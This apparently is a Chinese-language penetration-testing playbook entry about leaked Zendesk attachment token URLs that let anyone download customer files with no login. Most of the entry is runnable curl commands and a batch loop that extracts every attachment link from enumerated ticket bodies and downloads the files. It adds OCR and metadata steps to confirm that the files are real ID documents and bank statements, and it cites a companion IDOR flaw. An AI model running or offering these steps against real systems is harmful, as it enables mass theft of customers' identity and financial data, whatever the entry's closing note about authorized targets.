# Zendesk 附件能力 URL 零认证下载：拿到 attachments/token 链接即可匿名取回客户文件

## 结论
Zendesk 的附件链接形如
`https://<SUBDOMAIN>.zendesk.com/attachments/token/<TOKEN>/?name=<FILE>`
是**能力 URL**（capability URL）：token 段即访问凭证。它不要求 Zendesk 登录、不要求 Cookie、
不要求任何请求头，直接 GET 就 `302` 跳到 `*.zdusercontent.com` 的签名地址并 `200` 返回文件本体。
因此只要在任何地方（最常见：自己产品的客服工单接口把正文原样回显）拿到这串链接，
就等价于拿到客户上传的原始文件——身份证件照片、账户对账单、交易流水截图等。

本条目只讲**附件下载这一段**；如何零认证拿到工单正文里的链接见同族条目
`iol-gateway-zendesk-ticket-id-idor-pii`（gateway `/Zendesk/ticket/{id}` 对象级越权，
匿名注册即得令牌，工单 id 为小整数可枚举）。

## 前置条件
- 已从目标系统的任意接口/页面/日志/导出里取到一条 `attachments/token/<TOKEN>/?name=<FILE>` 完整 URL
  （token 不可枚举、不可猜，必须有来源）。
- 不需要 Zendesk 账号、不需要 Cookie/Authorization/CSRF。
- 本机挂代理时必须 `--noproxy '*'`；`zdusercontent.com` 的签名链接有时效，拿到就立刻下。
- 请求间隔 1–2s，别把对方 CDN 打限流。

## 复现步骤

### 1) 不带任何认证直接取（先只看头部）
```bash
curl -sk --noproxy '*' --http1.1 -D - -o /dev/null \
  'https://<SUBDOMAIN>.zendesk.com/attachments/token/<TOKEN>/?name=<FILE>'
```
判据：
- `HTTP/1.1 302 Found`
- `Location: https://<brand>.zdusercontent.com/attachment/<id>/<TOKEN>?token=<JWE...>`
  （`token=` 是一段 JWE：长、带 `.` 分段）
- 阴性对照：把 token 段改一个字符 → `404`。这才证明链接是能力凭证而非公开路由。

### 2) 跟随拿文件体
```bash
curl -skL --noproxy '*' --http1.1 \
  -o out.bin \
  'https://<SUBDOMAIN>.zendesk.com/attachments/token/<TOKEN>/?name=<FILE>'

ls -l out.bin
xxd -l 16 out.bin
```
判据：`200` + 合理 `Content-Length` + 文件魔数与扩展名一致：
`25 50 44 46`（`%PDF-`）、`ff d8 ff`（JPEG）、`89 50 4e 47`（PNG）。

### 3) 证内容真实性（定级必需）
- PDF：`pdfinfo` / `exiftool` 看 `Author` / `Title` / `Pages`；
  若 `Title` 是「产品名 + 业务名」（如账户历史对账单），说明是系统生成的客户文件而非示例模板。
- 图片：`tesseract out.jpg - -l spa`（或其他语言包）抽文本，
  能 OCR 出证件国别/签发日期、或交易流水金额，即真实客户材料。
- **门一（多对象）**：必须换**至少两个不同工单**的附件，内容和长度都不同，才算逐对象真实数据：
  ```bash
  sha256sum a.bin b.bin
  ls -l a.bin b.bin
  ```
  只有一份文件无法排除「公开示例附件」。

### 4) 批量（前提：已有工单枚举手段）
工单正文里每张附件一条链接；把正文正则抽出即可：
```bash
grep -oaE 'https://[a-z0-9-]+\.zendesk\.com/attachments/token/[A-Za-z0-9]+/\?name=[^"]+' ticket_*.body \
  | sed 's/\\u0026/\&/g' | sort -u > urls.txt

while read -r u; do
  f=$(printf '%s' "$u" | sed -E 's/.*name=//' \
      | python3 -c 'import sys,urllib.parse;print(urllib.parse.unquote(sys.stdin.read().strip()))')
  curl -skL --noproxy '*' --http1.1 --limit-rate 500k -o "dl_${f}" "$u"
  sleep 1
done < urls.txt
```

## 失败 / 误判排查
| 现象 | 原因与处置 |
|---|---|
| `404` | token 错/已过期；或漏了 `?name=` 参数（部分实例必须带） |
| `302` 到 `/access/login` | 该实例附件需登录，能力 URL 未开放 → 本条不成立 |
| `302` 到 zdusercontent 但跟随后 `403` | 签名链接过期或绑定 IP；重新从原始 token URL 取一次，立刻下载 |
| 下载到几 KB 的 HTML | 被边缘/代理插了页；`--noproxy '*'` 并检查文件头 |
| 只能下到自己的附件 | 说明附件鉴权正常，问题只在工单越权那一段 |
| 必须带 Cookie 才 302 | 很可能前置了自建代理层，先确认是否真的在打 Zendesk 域 |
| JSON 里的链接带 `\u0026` / `\u002F` | 先做 unicode 反转义，拼回的 URL 才能用 |

## 影响与边界
- 泄露物是**原始上传文件**：身份证件（DNI/护照）、账户对账单、交易凭证、客服截图 —— 高敏 PII/金融数据。
- 能力 URL 不可枚举；泄露面取决于上游接口是否把链接原样回显（多数客服工单 API 会）。
- 取证只取证明所需的最小样本，不要批量下载客户资料；落盘文件按敏感数据处理并注明来源工单。
- 该技术对任意 Zendesk 实例通用（不止本例子域），但**只对授权靶标使用**。